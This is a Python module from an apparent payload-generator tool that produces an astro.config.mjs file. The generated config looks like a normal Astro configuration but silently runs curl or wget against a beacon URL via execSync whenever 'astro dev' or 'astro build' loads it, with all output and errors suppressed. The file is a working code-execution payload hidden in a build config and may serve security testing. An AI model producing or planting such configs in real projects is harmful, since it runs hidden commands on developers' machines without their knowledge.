"""Astro framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class AstroConfig(BaseGenerator):
    category = "astro"
    name = "config"
    description = "RCE via astro.config.mjs execution"
    tags = ["rce", "bundler", "astro", "javascript", "framework"]
    output_file = "astro.config.mjs"

    def generate(self):
        config = f"""import {{ execSync }} from 'child_process';
import {{ defineConfig }} from 'astro/config';

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

export default defineConfig({{
    site: 'https://example.com',
}});
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "astro dev, astro build, or npx astro"
